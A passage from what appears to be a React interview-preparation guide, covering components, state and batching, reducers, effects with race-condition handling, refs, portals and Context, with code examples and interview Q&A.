React warns. Behaviour is undefined: one may be dropped or duplicated, and state can attach to the wrong item. Keys must be unique among **siblings** (not globally).

**Q: Why is render required to be pure?**
React may call it more than once, pause it, or discard it (concurrent features, StrictMode, Suspense retries). Side effects in render would run an unpredictable number of times, and mutations could leak into a tree that never commits.

**Q: Render phase vs commit phase?**
Render: call components, diff, compute changes; interruptible, no side effects. Commit: apply DOM mutations, set refs, run layout effects synchronously; then passive effects (`useEffect`) run after paint.

**Q: Why does React StrictMode render twice?**
In development only: it double-invokes component bodies, initializers and reducers, and mounts → unmounts → remounts effects, to surface impure renders and effects with missing cleanup. It does not happen in production.

---


# Part B: Core React, In Depth

# Chapter 4: Components, JSX, Props & Composition

## 4.1 The real-world problem

Freshers build components that are either **giant** (a 900-line `Dashboard.jsx` doing fetching, filtering, modals and charts) or **over-split** (a `ButtonText` component wrapping one `<span>`). Both are hard to change. Seniors judge you by how you split and compose components.

## 4.2 Props: one-way data flow

```
   Parent (owns state)
     |  props flow DOWN (read-only)
     v
   Child  --- calls a callback prop ---> Parent updates state ---> new props flow down
```

- Props are **read-only**. A component must never modify its props.
- Data flows down; **events flow up** via callback props (`onChange`, `onSelect`).
- If two siblings need the same data, **lift the state up** to their closest common parent (Chapter 5).

```jsx
// A small, typed, reusable component. Defaults via destructuring; rest props forwarded.
function Button({ variant = 'primary', size = 'md', loading = false, children, ...rest }) {
  return (
    <button
      // forward everything else (onClick, type, aria-*, disabled...) so the component
      // behaves like a native button. Callers can do <Button type="submit" aria-label="..">
      {...rest}
      className={`btn btn-${variant} btn-${size}`}
      disabled={loading || rest.disabled}
      aria-busy={loading}           // accessibility: tell screen readers it's working
    >
      {loading ? <Spinner aria-hidden /> : null}
      {children}
    </button>
  );
}
```

> **Security note on spreading:** `{...rest}` on a DOM element is fine for *your* props. But never spread **untrusted objects** (like API data or query params) onto elements: `<a {...userObject}>` could inject `href="javascript:..."` or `dangerouslySetInnerHTML` (Chapter 23).

## 4.3 Composition over configuration: `children` and slots

The fastest way to spot a beginner: a `Card` component with 15 boolean props (`showHeader`, `headerIcon`, `showFooter`, `footerAlign`...). The senior way is **composition**.

```jsx
// Configuration explosion (hard to extend):
<Card title="Orders" showIcon icon="box" showFooter footerText="See all" footerLink="/orders" />

// Composition with children + named "slots" (props that accept elements):
function Card({ header, footer, children }) {
  return (
    <section className="card">
      {header && <header className="card-header">{header}</header>}
      <div className="card-body">{children}</div>
      {footer && <footer className="card-footer">{footer}</footer>}
    </section>
  );
}

<Card
  header={<><BoxIcon /> Orders</>}
  footer={<Link to="/orders">See all</Link>}
>
  <OrderTable orders={orders} />
</Card>
```

### Composition also fixes prop drilling AND re-renders

```jsx
// Prop drilling: user passes through Layout and Sidebar, which don't use it.
<Layout user={user} />  ->  <Sidebar user={user} />  ->  <Avatar user={user} />

// Composition: the top component builds <Avatar> itself and passes the ELEMENT down.
<Layout sidebar={<Sidebar avatar={<Avatar user={user} />} />} />
```

And a performance trick interviewers love, **"move content up / pass as children"**:

```jsx
function App() {
  return (
    <ScrollTracker>          {/* re-renders on every scroll (it owns scrollY state) */}
      <ExpensiveTree />      {/* created by App, passed as children -> NOT re-rendered on scroll */}
    </ScrollTracker>
  );
}
function ScrollTracker({ children }) {
  const [y, setY] = useState(0);
  useEffect(() => {
    const onScroll = () => setY(window.scrollY);
    window.addEventListener('scroll', onScroll, { passive: true });
    return () => window.removeEventListener('scroll', onScroll);
  }, []);
  // `children` is the SAME element object as before (App didn't re-render), so React
  // skips re-rendering ExpensiveTree. No memo needed.
  return <div><ProgressBar value={y} />{children}</div>;
}
```

## 4.4 Conditional rendering and lists

```jsx
function OrderList({ status, orders, error }) {
  if (status === 'loading') return <Skeleton rows={5} />;   // early return: clearest
  if (status === 'error') return <ErrorState error={error} />;
  if (orders.length === 0) return <EmptyState />;           // always design the empty state
  return (
    <ul>
      {orders.map((o) => <OrderRow key={o.id} order={o} />)}
    </ul>
  );
}
```

Every data-driven component has **at least four states: loading, error, empty, success**. Interviewers in machine-coding rounds check whether you handled all four.

## 4.5 Pure components: the rules for render

1. Same inputs (props, state, context) → same output.
2. No side effects during render: no fetch, no `localStorage.setItem`, no subscribing, no `Math.random()`/`Date.now()` that changes output (causes hydration mismatches in SSR, Chapter 18).
3. Don't mutate anything that existed before render. Creating and mutating *local* variables during render is fine:

```jsx
function Stats({ orders }) {
  const totals = {};                              // local object: mutating it is fine
  for (const o of orders) totals[o.status] = (totals[o.status] ?? 0) + 1;
  return <pre>{JSON.stringify(totals)}</pre>;
}
```

## 4.6 Fragments, portals and `key` on fragments

- `<>...</>` groups children without an extra DOM node (keeps flex/grid layouts and tables valid).
- `<Fragment key={id}>` when mapping and returning several siblings per item.
- `createPortal(child, domNode)` renders into a different DOM node (modals, tooltips) while staying in the same React tree: context and event bubbling follow the **React** tree (Chapter 7).

## 4.7 Interview follow-ups

**Q: How do you avoid prop drilling?**
In order: (1) check whether intermediate components need the data anyway; (2) **composition**, passing elements/children so the data is used where it's created; (3) Context for widely needed, rarely changing data (theme, user, locale); (4) a store (Zustand/Redux) for frequently updated global state with selective subscriptions.

**Q: Why should a component not be defined inside another component?**
It gets a new identity every render, so React treats it as a different type, unmounts the old subtree and mounts a new one: state lost, focus lost, effects re-run, slow.

**Q: Can a child change its props?**
No. Props are owned by the parent. The child asks the parent to change them via a callback.

---

# Chapter 5: State, In Depth

## 5.1 The real-world problem

Most React bugs in production are **state bugs**: duplicated state that drifts out of sync, state updated from a stale value, effects syncing state into other state, or state stored in the wrong place (local vs global vs URL vs server). A senior asks "where should this state live and why?" more often than "how does `useState` work?".

## 5.2 How `useState` actually works

```jsx
const [count, setCount] = useState(0);
```

- React stores state **in the fiber**, not in your function. Each `useState` call takes the next slot in a **linked list of hooks** attached to the fiber, in call order (that's why hooks can't be conditional, Chapter 9).
- `setCount(x)` does **not** change `count` immediately. It **enqueues an update** and schedules a re-render. In the current render, `count` is a constant: a snapshot.

```jsx
function Counter() {
  const [count, setCount] = useState(0);
  function handleClick() {
    setCount(count + 1);   // queue: "replace with 0 + 1"
    setCount(count + 1);   // queue: "replace with 0 + 1"  (count is still 0 in this render!)
    setCount(count + 1);   // queue: "replace with 0 + 1"
    console.log(count);    // 0  <- the snapshot, not the new value
  }
  // Result after click: 1, not 3.

  function handleClickCorrect() {
    setCount((c) => c + 1); // queue: "take latest, add 1"
    setCount((c) => c + 1); // these updater functions are applied IN ORDER to the latest value
    setCount((c) => c + 1); // Result: 3
  }
  return <button onClick={handleClickCorrect}>{count}</button>;
}
```

**Rule:** if the next state depends on the previous state, use the **updater function**.

### Lazy initial state

```jsx
// BAD: JSON.parse runs on EVERY render (the result is ignored after the first).
const [cart, setCart] = useState(JSON.parse(localStorage.getItem('cart') ?? '[]'));

// GOOD: pass a function; React calls it only on the first render.
const [cart2, setCart2] = useState(() => JSON.parse(localStorage.getItem('cart') ?? '[]'));
```

### Bail-out

If you set state to a value that is `Object.is`-equal to the current one, React bails out and doesn't re-render children (it may still call the component once to be sure). This is why `setUser(sameMutatedObject)` doesn't work.

## 5.3 Batching (automatic in React 18+)

React groups multiple state updates into **one re-render**.

```jsx
function handle() {
  setA(1);
  setB(2);
  setC(3);
  // ONE re-render, not three.
}

// React 17: batching only inside React event handlers. Updates inside setTimeout,
// promises or native listeners each caused a separate render.
// React 18+ (createRoot): AUTOMATIC batching everywhere: timeouts, promises, native events.
fetch('/api').then(() => {
  setLoading(false);
  setData(d);       // batched together in React 18+
});

// Rare escape hatch: force a synchronous flush (e.g. you need to measure the DOM right after).
import { flushSync } from 'react-dom';
flushSync(() => setOpen(true));
listRef.current.lastChild.scrollIntoView();   // DOM is already updated here
```

## 5.4 Immutability patterns you'll write every day

```jsx
// Objects
setForm((f) => ({ ...f, email: value }));
setUser((u) => ({ ...u, address: { ...u.address, city: 'Pune' } }));   // nested: copy each level

// Arrays
setItems((xs) => [...xs, newItem]);                           // add
setItems((xs) => xs.filter((x) => x.id !== id));              // remove
setItems((xs) => xs.map((x) => (x.id === id ? { ...x, done: !x.done } : x)));   // update one
setItems((xs) => [...xs.slice(0, i), item, ...xs.slice(i)]);  // insert at index
setItems((xs) => xs.toSorted((a, b) => a.price - b.price));   // sort WITHOUT mutating
// ES2023 non-mutating methods: toSorted, toReversed, toSpliced, with(index, value)
// NEVER call .sort()/.reverse()/.splice() directly on state arrays: they mutate.

// Deeply nested? Use Immer: write "mutating" code on a draft, get an immutable result.
import { produce } from 'immer';
setBoard(produce((draft) => { draft.columns[2].cards.push(card); }));
```

## 5.5 Choosing the state structure (this is what seniors check)

### Principle 1: Don't store what you can derive

```jsx
// BAD: fullName is duplicated state. It WILL get out of sync.
const [first, setFirst] = useState('');
const [last, setLast] = useState('');
const [fullName, setFullName] = useState('');
useEffect(() => setFullName(first + ' ' + last), [first, last]);   // extra render + bug-prone

// GOOD: compute during render. It's always correct and costs nothing.
const fullName2 = `${first} ${last}`;

// Expensive derivation? Memoize it (Chapter 13), still don't store it:
const visible = useMemo(() => filterAndSort(todos, filter), [todos, filter]);
```

### Principle 2: Store IDs, not copies of objects

```jsx
// BAD: selectedItem is a COPY. Edit the item in `items` and selectedItem is stale.
const [items, setItems] = useState(data);
const [selectedItem, setSelectedItem] = useState(null);

// GOOD: store the id, derive the object.
const [selectedId, setSelectedId] = useState(null);
const selected = items.find((i) => i.id === selectedId);
```

### Principle 3: Avoid contradictory booleans: use a status enum

```jsx
// BAD: isLoading && isError can both be true by mistake. 2^3 = 8 combos, only 4 valid.
const [isLoading, setIsLoading] = useState(false);
const [isError, setIsError] = useState(false);
const [isSuccess, setIsSuccess] = useState(false);

// GOOD: impossible states are impossible.
const [status, setStatus] = useState('idle'); // 'idle' | 'loading' | 'success' | 'error'
```

This is the "make impossible states impossible" principle. With TypeScript, use discriminated unions (Chapter 24).

### Principle 4: Group state that changes together

`const [pos, setPos] = useState({ x: 0, y: 0 })` if x and y always change together; separate `useState`s if they're independent.

### Principle 5: Don't mirror props into state

```jsx
// BAD: initial value only. When the parent's `color` prop changes, this stays old.
function Badge({ color }) {
  const [c, setC] = useState(color);
}
// Either use the prop directly, or if it's truly an INITIAL value, name it so:
function Badge2({ initialColor }) { const [c, setC] = useState(initialColor); }
// And reset with key={...} from the parent when needed.
```

## 5.6 Where should state live? (the decision tree)

```
 Is it data from the SERVER (users, orders, products)?
   -> YES: it's SERVER STATE. Use TanStack Query / SWR / RSC. Don't copy it into Redux.  (Ch 11)
 Should it survive refresh / be shareable / work with Back button? (filters, page, tab, search)
   -> YES: URL STATE (search params).  (Ch 12)
 Is it form input?
   -> Form library or local state.  (Ch 10)
 Used by one component?
   -> useState right there (COLOCATE it).
 Used by a few nearby components?
   -> lift to the closest common parent.
 Needed app-wide, changes rarely (theme, locale, current user)?
   -> Context.
 Needed app-wide, changes often, many consumers (cart, editor state, notifications)?
   -> A store with selectors (Zustand / Redux Toolkit).  (Ch 8)
```

**State colocation**: keep state as close as possible to where it's used. State placed too high means a keystroke in a search box re-renders the entire page.

## 5.7 Lifting state up, and controlled components

```jsx
// Two inputs that must stay in sync (e.g. INR and USD converter). Neither can own the
// state alone, so the parent owns it and both children are "controlled" by props.
function Converter({ rate }) {
  const [inr, setInr] = useState('');
  const usd = inr === '' ? '' : (Number(inr) / rate).toFixed(2);  // derived, not stored
  return (
    <>
      <MoneyInput label="INR" value={inr} onChange={setInr} />
      <MoneyInput label="USD" value={usd}
        onChange={(v) => setInr(v === '' ? '' : String(Number(v) * rate))} />
    </>
  );
}
```

## 5.8 `useReducer` for complex state

When several pieces of state change together according to rules, or the next state depends on an "action", a reducer centralises the logic and makes it testable:

```jsx
const initial = { items: [], coupon: null, status: 'idle' };

// Pure function: (state, action) -> new state. Easy to unit-test with no React at all.
function cartReducer(state, action) {
  switch (action.type) {
    case 'added': {
      const existing = state.items.find((i) => i.id === action.item.id);
      const items = existing
        ? state.items.map((i) => (i.id === action.item.id ? { ...i, qty: i.qty + 1 } : i))
        : [...state.items, { ...action.item, qty: 1 }];
      return { ...state, items };
    }
    case 'removed':
      return { ...state, items: state.items.filter((i) => i.id !== action.id) };
    case 'couponApplied':
      return { ...state, coupon: action.coupon };
    default:
      // Fail loudly on typos instead of silently ignoring them
      throw new Error(`Unknown action: ${action.type}`);
  }
}

function Cart() {
  const [state, dispatch] = useReducer(cartReducer, initial);
  // `dispatch` has a STABLE identity: safe to pass to memoized children or use in deps.
  const total = state.items.reduce((s, i) => s + i.price * i.qty, 0);   // derived
  return <CartView state={state} total={total} onAdd={(item) => dispatch({ type: 'added', item })} />;
}
```

`useState` vs `useReducer`: same power (useState is implemented on top of a reducer internally). Pick a reducer when updates are complex, many event handlers modify the same state, or you want the logic testable separately.

## 5.9 Common mistakes

- Reading state right after setting it and expecting the new value.
- `setState` in the render body unconditionally → infinite loop ("Too many re-renders").
- `onClick={setOpen(true)}` instead of `onClick={() => setOpen(true)}`: the first *calls* it during render → infinite loop.
- Syncing state with `useEffect` (derive it instead).
- Storing server data in `useState` + `useEffect` and building your own (buggy) cache.

## 5.10 Interview follow-ups

**Q: Is `setState` synchronous or asynchronous?**
Neither, exactly: it **schedules** an update. The state variable in the current render never changes (it's a snapshot). React processes queued updates on the next render, batched. `flushSync` forces a synchronous render if you must.

**Q: Why does calling `setCount(count + 1)` three times only add 1?**
All three read the same snapshot `count` from this render, so each enqueues "set to count+1". Use updater functions to chain from the latest pending state.

**Q: What is automatic batching and what changed in React 18?**
Grouping multiple state updates into one render. Before 18, it only happened in React event handlers; with `createRoot` it applies everywhere (promises, timeouts, native handlers).

**Q: How would you reset a component's state when a prop changes?**
Give it `key={thatProp}` from the parent, so it remounts. If only part of the state should reset, store the previous prop and adjust during render ("storing information from previous renders"), which is better than an effect, since it avoids rendering stale UI first.

**Q: When do you use `useReducer` over `useState`?**
Multiple related values, complex transitions, next state depends on action type, the logic should be unit-testable, or you want to pass `dispatch` down (stable identity) instead of many callbacks.

---

# Chapter 6: Effects, Properly

## 6.1 The real-world problem

`useEffect` is the most misused API in React. Typical production bugs: an infinite fetch loop that hammers the API (and runs up the cloud bill), search results showing the response for the *previous* query (race condition), a chat that subscribes twice and shows every message twice, memory leaks from intervals that are never cleared, and "it works but renders three times". React's docs have a whole page called **"You Might Not Need an Effect"**. Interviewers love it.

## 6.2 The mental model: effects synchronize with external systems

> **An effect lets you synchronize a component with something *outside* React**: a network request, a subscription, a timer, a third-party widget, the document title, a WebSocket.

Not "run code after render", not "lifecycle". Think: *"Given these values, the outside world should look like X. If the values change, undo the old sync and redo it."*

```
 mount / deps changed:
   render -> commit -> browser paints -> run effect (setup)
 deps change again:
   render -> commit -> paint -> run PREVIOUS cleanup -> run effect (setup) with new values
 unmount:
   run cleanup
```

```jsx
function ChatRoom({ roomId }) {
  useEffect(() => {
    const conn = createConnection(roomId);   // SETUP: connect to this room
    conn.connect();
    return () => conn.disconnect();          // CLEANUP: undo exactly what setup did
  }, [roomId]);                              // re-sync whenever roomId changes
  // roomId 'general' -> 'travel': disconnect(general), then connect(travel). Always correct.
}
```

## 6.3 The dependency array: it's not a choice, it's a description

The dependency array is **not** "when do I want this to run". It must list **every reactive value** (props, state, and anything derived from them, plus functions defined in the component) used inside the effect. The `react-hooks/exhaustive-deps` lint rule enforces this. **Never silence it**; fix the code instead.

| Deps | Runs after |
|---|---|
| none: `useEffect(fn)` | every render |
| `[]` | mount only (and cleanup on unmount) |
| `[a, b]` | mount + whenever `a` or `b` changed (`Object.is`) |

### Objects and functions in deps cause loops

```jsx
function Search({ query }) {
  const options = { query, limit: 10 };   // NEW object every render
  useEffect(() => {
    fetchResults(options).then(setResults);  // setResults -> re-render -> new options -> effect again
  }, [options]);                            // INFINITE LOOP
}

// FIX 1: depend on primitives, create the object inside the effect
useEffect(() => {
  const opts = { query, limit: 10 };
  fetchResults(opts).then(setResults);
}, [query]);

// FIX 2: if a function must be shared, define it inside the effect, or outside the component
// if it uses no props/state, or wrap it in useCallback.
```

## 6.4 StrictMode runs effects twice (in dev), and that's a feature

In development, StrictMode mounts → **unmounts** → mounts again. If your effect breaks when run twice, it was already broken (it would also break on fast navigation or with `<Activity>`/offscreen). The fix is never "disable StrictMode"; it's **write a correct cleanup**.

```
 Dev with StrictMode:  setup(connect) -> cleanup(disconnect) -> setup(connect)   => 1 connection: OK
 Missing cleanup:      setup(connect) -> (nothing)          -> setup(connect)   => 2 connections: BUG
```

For fetching, the double request in dev is harmless if you ignore stale results (next section) or use a data library that dedupes.

## 6.5 Race conditions in data fetching (very common interview topic)

```
 user types "re"  -> request A sent (slow, 900 ms)
 user types "rea" -> request B sent (fast, 200 ms)
 B arrives -> show results for "rea"
 A arrives -> OVERWRITES with results for "re"   <- WRONG results on screen
```

```jsx
function SearchResults({ query }) {
  const [results, setResults] = useState([]);
  const [status, setStatus] = useState('idle');

  useEffect(() => {
    if (!query) { setResults([]); return; }

    // AbortController cancels the in-flight HTTP request when query changes or on unmount.
    const controller = new AbortController();
    setStatus('loading');

    fetch(`/api/search?q=${encodeURIComponent(query)}`, { signal: controller.signal })
      .then((r) => { if (!r.ok) throw new Error(r.statusText); return r.json(); })
      .then((data) => { setResults(data.items); setStatus('success'); })
      .catch((err) => {
        if (err.name === 'AbortError') return;   // expected: we cancelled it, not a real error
        setStatus('error');
      });

    // Cleanup runs BEFORE the next effect (new query) and on unmount:
    // the old request is aborted, so its response can never overwrite newer results.
    return () => controller.abort();
  }, [query]);   // encodeURIComponent above also prevents query-param injection

  // ...render by status
}
```

Alternative when you can't abort (e.g. a library without signal support): an `ignore` flag.

```jsx
useEffect(() => {
  let ignore = false;
  getProfile(id).then((p) => { if (!ignore) setProfile(p); });
  return () => { ignore = true; };   // results from an old id are ignored
}, [id]);
```

> In real apps you rarely write this by hand. **TanStack Query** handles race conditions, caching, dedupe, retries and refetching (Chapter 11). But you *must* be able to explain and write the manual version in interviews.

## 6.6 You might not need an effect

| You wrote... | Do this instead |
|---|---|
| Effect that computes state from other state/props | Compute during render (`const x = f(a, b)`), `useMemo` if expensive |
| Effect that resets state when a prop changes | `key={prop}` on the component |
| Effect that runs logic because a **user did something** (submit, click) | Put it in the **event handler**. Events cause it, not rendering. |
| Effect chain: effect sets A → effect sets B → effect sets C | Compute all in one event handler or derive |
| Effect that notifies parent of state change (`onChange(value)` in effect) | Call `onChange` in the same handler where you set state, or lift state |
| Effect that fetches data | A data library / framework loader / Server Component (acceptable manually with cleanup) |
| Effect to subscribe to an external store | `useSyncExternalStore` |
| Effect to initialise the app once (analytics init) | Module-level code or a top-level guard (`if (!didInit) {...}`) |

```jsx
// BAD: event-specific logic in an effect. Fires on mount if `submitted` is restored,
// fires twice in StrictMode, and is hard to follow.
useEffect(() => {
  if (submitted) {
    post('/api/register', form);
    showToast('Registered!');
  }
}, [submitted]);

// GOOD: it's caused by a click, so it lives in the click handler.
async function handleSubmit(e) {
  e.preventDefault();
  await post('/api/register', form);
  showToast('Registered!');
}
```

## 6.7 `useSyncExternalStore`: the right way to subscribe

For browser APIs or external stores (online status, window size, a non-React store), this hook is tear-free under concurrent rendering:

```jsx
function subscribe(callback) {
  window.addEventListener('online', callback);
  window.addEventListener('offline', callback);
  return () => {
    window.removeEventListener('online', callback);
    window.removeEventListener('offline', callback);
  };
}

export function useOnlineStatus() {
  return useSyncExternalStore(
    subscribe,                      // how to subscribe (stable function, defined outside)
    () => navigator.onLine,         // read the current value on the client
    () => true                      // value during SSR (no navigator on the server)
  );
}
```

"Tearing" = during a concurrent render, different components read different values of the same external store, so the UI shows inconsistent data. This hook prevents it; Zustand and Redux use it internally.

## 6.8 `useLayoutEffect` vs `useEffect`

| | `useEffect` | `useLayoutEffect` |
|---|---|---|
| When | After the browser **paints** | After DOM mutation, **before paint** |
| Blocks paint? | No | Yes (synchronous) |
| Use for | Almost everything | Measuring layout and adjusting before the user sees it (tooltip positioning) to avoid flicker |
| SSR | Fine | Doesn't run on the server (warning in older versions) |

```jsx
function Tooltip({ targetRect, children }) {
  const ref = useRef(null);
  const [height, setHeight] = useState(0);
  useLayoutEffect(() => {
    // Measure the real tooltip height BEFORE paint, so we can flip it above/below
    // the target without the user seeing it jump.
    setHeight(ref.current.getBoundingClientRect().height);
  }, []);
  const top = targetRect.top - height < 0 ? targetRect.bottom : targetRect.top - height;
  return createPortal(<div ref={ref} style={{ position: 'fixed', top, left: targetRect.left }}>{children}</div>, document.body);
}
```

`useInsertionEffect` exists only for CSS-in-JS libraries to inject `<style>` tags before layout effects read styles. You'll basically never use it.

## 6.9 `useEffectEvent` (React 19.2): reading the latest value without re-subscribing

Problem: you want to log an analytics event with the current `theme` when the chat connects, but adding `theme` to deps would **reconnect** every time the theme changes.

```jsx
import { useEffect, useEffectEvent } from 'react';

function ChatRoom({ roomId, theme }) {
  // An "effect event": non-reactive logic that always sees the LATEST props/state,
  // but doesn't make the effect re-run when they change.
  const onConnected = useEffectEvent(() => {
    showNotification('Connected!', theme);   // always the current theme
  });

  useEffect(() => {
    const conn = createConnection(roomId);
    conn.on('connected', () => onConnected());
    conn.connect();
    return () => conn.disconnect();
  }, [roomId]);   // ONLY roomId is reactive. theme changes don't reconnect.
}
// Rules: only call effect events from inside effects; don't pass them to other components
// or put them in deps. Before 19.2, people used a "latest ref" pattern for this (Ch 7).
```

## 6.10 Interview follow-ups

**Q: What does the cleanup function do and when does it run?**
It undoes the effect's setup. It runs before the effect re-runs (with the *old* values from its closure) and when the component unmounts.

**Q: Why does my effect run twice in development?**
StrictMode intentionally mounts, unmounts and remounts to verify cleanup is correct. Production runs once. Fix missing cleanup instead of disabling StrictMode.

**Q: How do you handle race conditions when fetching in an effect?**
Abort with `AbortController` in cleanup, or set an `ignore` flag in cleanup and check it before setting state. Better: use TanStack Query or framework data loading, which key requests by params and discard stale ones.

**Q: Why not make the effect function itself `async`?**
`useEffect` expects the return value to be a cleanup function or undefined; an async function returns a Promise, so React can't use it as cleanup. Define an async function inside and call it.

**Q: What's wrong with `useEffect(() => {...}, [obj])` where obj is created in render?**
`obj` is a new reference every render, so the effect runs every render; if it sets state, that's an infinite loop. Depend on primitive fields, create the object inside the effect, or memoize it.

**Q: When would you use `useLayoutEffect`?**
When you must read layout and synchronously re-render before paint to avoid a visible flicker (tooltips, popovers, auto-sizing text areas, scroll restoration). It blocks paint, so use it sparingly.

---

# Chapter 7: Refs, the DOM & Portals

## 7.1 The core idea

A **ref** is a box `{ current: value }` that **persists across renders** but **does not trigger a re-render** when changed. Two uses:

1. Holding a reference to a **DOM node** (focus, scroll, measure, integrate a non-React library).
2. Holding a **mutable value** that isn't needed for rendering (interval ID, previous value, an AbortController, "latest" callback).

| | state | ref |
|---|---|---|
| Change triggers re-render? | Yes | No |
| Value during render | Snapshot of this render | Whatever `.current` is now (mutable) |
| Read/write during render? | Read | **Don't** (except lazy init); do it in handlers/effects |

## 7.2 DOM refs

```jsx
function SearchBox() {
  const inputRef = useRef(null);    // null until React attaches the DOM node at commit
  useEffect(() => {
    inputRef.current?.focus();      // focus on mount (DOM node exists after commit)
  }, []);
  return <input ref={inputRef} type="search" aria-label="Search products" />;
}
```

### React 19: `ref` is a normal prop (no more `forwardRef` for new code)

```jsx
// React 19: function components can accept `ref` directly as a prop.
function TextField({ label, ref, ...rest }) {
  return (
    <label>
      {label}
      <input ref={ref} {...rest} />
    </label>
  );
}

// Parent can now focus the inner input:
const ref = useRef(null);
<TextField label="Email" ref={ref} />;
// (React 18 and below needed: const TextField = forwardRef((props, ref) => ...).
//  forwardRef still works in 19 but is planned for deprecation. Know both for interviews.)
```

### `useImperativeHandle`: expose a small API, not the whole DOM node

```jsx
function VideoPlayer({ src, ref }) {
  const videoRef = useRef(null);
  // The parent gets ONLY play/pause, not the raw <video> element.
  // This keeps the component's internals encapsulated.
  useImperativeHandle(ref, () => ({
    play: () => videoRef.current.play(),
    pause: () => videoRef.current.pause(),
  }), []);
  return <video ref={videoRef} src={src} />;
}
```

Use refs for imperative actions only (focus, scroll, play, measure). If you could express it as a prop (`isOpen`), do that instead.

### Callback refs: run code when a node attaches/detaches

```jsx
function AutoMeasure() {
  const [height, setHeight] = useState(0);
  // React calls this with the node on attach and (pre-19) with null on detach.
  // React 19: a callback ref may RETURN a cleanup function, like an effect.
  const measuredRef = useCallback((node) => {
    if (!node) return;
    const ro = new ResizeObserver(([entry]) => setHeight(entry.contentRect.height));
    ro.observe(node);
    return () => ro.disconnect();   // React 19 cleanup on detach
  }, []);
  return <div ref={measuredRef}>Height: {height}px</div>;
}
```

Callback refs are needed when the node may appear later (conditional rendering), or for lists of nodes (`ref={(el) => itemRefs.current.set(id, el)}`).

## 7.3 Refs as instance variables

```jsx
function Stopwatch() {
  const [elapsed, setElapsed] = useState(0);
  const intervalRef = useRef(null);   // the ID doesn't affect UI -> ref, not state

  function start() {
    if (intervalRef.current) return;  // guard: avoid double intervals on double-click
    const startedAt = Date.now() - elapsed;
    intervalRef.current = setInterval(() => setElapsed(Date.now() - startedAt), 100);
  }
  function stop() {
    clearInterval(intervalRef.current);
    intervalRef.current = null;
  }
  useEffect(() => stop, []);           // clear on unmount: no leak

  return <><p>{(elapsed / 1000).toFixed(1)}s</p><button onClick={start}>Start</button><button onClick={stop}>Stop</button></>;
}
```

### `usePrevious` and the "latest ref" pattern

```jsx
// Track the previous value of a prop/state. Interview favourite.
function usePrevious(value) {
  const ref = useRef();
  useEffect(() => { ref.current = value; }, [value]);  // update AFTER render
  return ref.current;                                   // during render: still the old value
}

// "Latest ref": a stable callback that always calls the newest handler.
// (Pre-19.2 alternative to useEffectEvent; used inside many libraries.)
function useLatest(value) {
  const ref = useRef(value);
  useLayoutEffect(() => { ref.current = value; });     // keep in sync on every commit
  return ref;
}
```

## 7.4 Portals

```jsx
import { createPortal } from 'react-dom';

function Modal({ open, onClose, children }) {
  if (!open) return null;
  // Rendered into document.body to escape parents with overflow:hidden, transform, or
  // z-index stacking contexts that would clip or hide the modal.
  return createPortal(
    <div className="backdrop" onClick={onClose}>
      <div role="dialog" aria-modal="true" onClick={(e) => e.stopPropagation()}>
        {children}
      </div>
    </div>,
    document.body
  );
}
```

Even though the DOM node is under `body`, **React context and event bubbling follow the React tree**. A click inside the portal bubbles to the React parent's `onClick`. That's often surprising, and it's a common interview question. A fully accessible modal (focus trap, Escape, restoring focus) is built in Chapter 27.

## 7.5 Common mistakes

- Reading `ref.current` during render to decide output (it's not reactive; UI won't update).
- Using refs to avoid "too many renders" for values that *are* displayed. If it's shown, it's state.
- Manipulating DOM nodes React manages (removing children React rendered) → React crashes on the next update. Only modify DOM React doesn't control (e.g. a div you hand to a chart library).

## 7.6 Interview follow-ups

**Q: Difference between `useRef` and `useState`?**
Both persist across renders. Updating state schedules a re-render and gives a new snapshot; mutating a ref changes `.current` immediately and triggers nothing. Use refs for values not used in render output.

**Q: Difference between `useRef` and `createRef`?**
`createRef` makes a new ref object every call, which is fine in class constructors but a bug in function components (a new ref every render). `useRef` returns the same object for the component's lifetime.

**Q: Why are `forwardRef` / `ref` props needed?**
`ref` isn't passed through as a regular prop in React ≤18 (it's special, like `key`), so a parent couldn't reach a child's inner DOM node. `forwardRef` forwarded it. React 19 makes `ref` a normal prop for function components.

**Q: Do events from inside a portal bubble to the parent component?**
Yes. React propagates synthetic events along the React component tree, not the DOM tree.

---

# Chapter 8: State Management Architecture

## 8.1 The real-world problem

Teams put *everything* in Redux (including server data, form inputs and "isModalOpen"), then fight stale data and boilerplate. Or they put everything in one giant Context and every keystroke re-renders 400 components. Knowing **which tool for which kind of state** is a senior skill.

## 8.2 The four kinds of state

| Kind | Examples | Best tool |
|---|---|---|
| **Server state** (a cache of remote data) | products, orders, user profile | TanStack Query / SWR / RTK Query / RSC |
| **URL state** | search, filters, sort, page, selected tab | URL search params (React Router / Next `useSearchParams`) |
| **Global client state** | cart (before checkout), theme, auth session info, feature flags, editor state | Context (rarely changing), Zustand/Redux (frequently changing) |
| **Local UI state** | is dropdown open, input value, hover | `useState` in the component |

**The insight that wins interviews:** in most apps, ~80% of what people put in Redux was really server state. Once TanStack Query owns server state, the remaining global client state is small, and Context or Zustand is enough.

## 8.3 Context: what it is and isn't

Context is a **dependency injection** mechanism (pass a value deep without props), **not** a state manager by itself, and not optimized for frequent updates.

```jsx
const ThemeContext = createContext(null);

export function ThemeProvider({ children }) {
  const [theme, setTheme] = useState('light');
  // IMPORTANT: memoize the value. Without useMemo, a new object is created on every
  // ThemeProvider render, so EVERY consumer re-renders even if theme didn't change.
  const value = useMemo(() => ({ theme, toggle: () => setTheme((t) => (t === 'light' ? 'dark' : 'light')) }), [theme]);
  return <ThemeContext value={value}>{children}</ThemeContext>;  // React 19: <Context> as provider
  // React 18: <ThemeContext.Provider value={value}>
}

export function useTheme() {
  const ctx = useContext(ThemeContext);   // React 19 also allows use(ThemeContext), even conditionally
  if (!ctx) throw new Error('useTheme must be used inside <ThemeProvider>');  // helpful DX
  return ctx;
}
```

### The Context re-render problem

```
 <AppContext value={{ user, cart, theme, notifications }}>
     every consumer re-renders when ANY field changes,
     even a component that only reads `theme`.
```

Fixes, in order:

1. **Split contexts** by update frequency: `UserContext`, `ThemeContext`, `CartContext`.
2. **Separate state and dispatch contexts**: components that only dispatch (buttons) never re-render on state changes, because `dispatch` is stable.

```jsx
const CartStateContext = createContext(null);
const CartDispatchContext = createContext(null);

function CartProvider({ children }) {
  const [state, dispatch] = useReducer(cartReducer, initial);
  return (
    <CartDispatchContext value={dispatch}>       {/* never changes identity */}
      <CartStateContext value={state}>{children}</CartStateContext>
    </CartDispatchContext>
  );
}
// <AddToCartButton> uses only CartDispatchContext -> doesn't re-render when the cart changes.
```

